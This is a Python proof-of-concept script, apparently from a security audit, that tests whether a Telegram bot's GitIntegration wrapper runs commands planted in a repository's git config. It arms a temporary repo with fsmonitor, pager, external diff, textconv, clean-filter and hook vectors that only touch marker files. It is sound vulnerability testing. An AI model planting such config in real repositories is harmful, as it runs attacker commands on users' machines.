"""F-10: /git ran repository-controlled commands in the bot process.

Original PoC: ``[core] fsmonitor = touch <marker>; echo`` in .git/config made
``GitIntegration.get_status`` create the marker (code execution outside any
sandbox). This version arms several vectors in a temporary repository:
core.fsmonitor, diff.external, diff textconv driver, a clean filter, a
core.pager and a post-index-change hook; every one only touches a marker file
inside the temp dir.

A control run with plain ``git`` proves the repository is hostile. VULNERABLE if
the wrapper (get_status / get_diff / get_file_history) fires any marker.
Also reports (as a functional note) whether the first status filename is intact.
"""

import asyncio
import os
import subprocess

from _common import FAKE_TOKEN, tmpdir, verdict


def git(repo, *args):
    env = {
        "PATH": os.environ["PATH"],
        "HOME": str(repo.parent),
        "GIT_CONFIG_NOSYSTEM": "1",
    }
    return subprocess.run(
        ["git", *args], cwd=repo, env=env, capture_output=True, text=True, check=True
    ).stdout


def build():
    root = tmpdir("poc-f10-")
    approved = root / "approved"
    repo = approved / "repo"
    markers = root / "markers"
    repo.mkdir(parents=True)
    markers.mkdir()
    git(repo, "init", "-q")
    git(repo, "config", "user.email", "p@example.com")
    git(repo, "config", "user.name", "poc")
    (repo / "README.md").write_text("readme\n")
    (repo / "data.txt").write_text("one\n")
    (repo / ".gitattributes").write_text("data.txt diff=pd filter=pf\n")
    git(repo, "add", ".")
    git(repo, "commit", "-qm", "init")
    hooks = root / "hooks"
    hooks.mkdir()
    hook = hooks / "post-index-change"
    hook.write_text(f"#!/bin/sh\ntouch '{markers}/hook'\n")
    hook.chmod(0o755)

    def touch(name):
        return f"touch '{markers}/{name}'"

    for key, value in {
        "core.fsmonitor": touch("fsmonitor") + "; echo",
        "core.pager": touch("core_pager") + "; cat",
        "core.hooksPath": str(hooks),
        "diff.external": f"sh -c '{touch('extdiff')}' #",
        "diff.pd.textconv": f"sh -c '{touch('textconv')}; cat \"$0\"'",
        "filter.pf.clean": f"sh -c '{touch('clean')}; cat'",
    }.items():
        git(repo, "config", key, value)
    (repo / "README.md").write_text("readme\nchanged\n")
    (repo / "data.txt").write_text("one\ntwo\n")
    for m in markers.iterdir():
        m.unlink()
    return approved, repo, markers


def fired(markers):
    return sorted(p.name for p in markers.iterdir())


def clear(markers):
    for p in markers.iterdir():
        p.unlink()


async def main():
    from src.bot.features.git_integration import GitIntegration
    from src.config.settings import Settings

    approved, repo, markers = build()

    # control: plain git is hostile in this repository
    env = {"PATH": os.environ["PATH"], "HOME": str(repo.parent)}
    for args in (["status", "--porcelain"], ["diff"]):
        subprocess.run(["git", *args], cwd=repo, env=env, capture_output=True)
    control = fired(markers)
    clear(markers)

    gi = GitIntegration(
        Settings(
            telegram_bot_token=FAKE_TOKEN,
            telegram_bot_username="poc_bot",
            approved_directory=approved,
            allowed_users=[1],
            _env_file=None,
        )
    )
    status = await gi.get_status(repo)
    await gi.get_diff(repo)
    await gi.get_file_history(repo, "data.txt")
    wrapper = fired(markers)

    names = sorted(status.modified + status.untracked)
    notes = [
        f"control (plain git) fired: {control}",
        f"wrapper fired: {wrapper}",
        f"status modified files: {names} (first-name truncation "
        f"{'PRESENT' if 'EADME.md' in names else 'absent'})",
    ]
    if not control:
        print("harness error: hostile repo did not fire with plain git")
        os._exit(2)
    verdict(
        bool(wrapper),
        (
            f"wrapper executed repository-controlled code: {wrapper}"
            if wrapper
            else "no repository-controlled code executed by the wrapper"
        ),
        notes,
    )


asyncio.run(main())
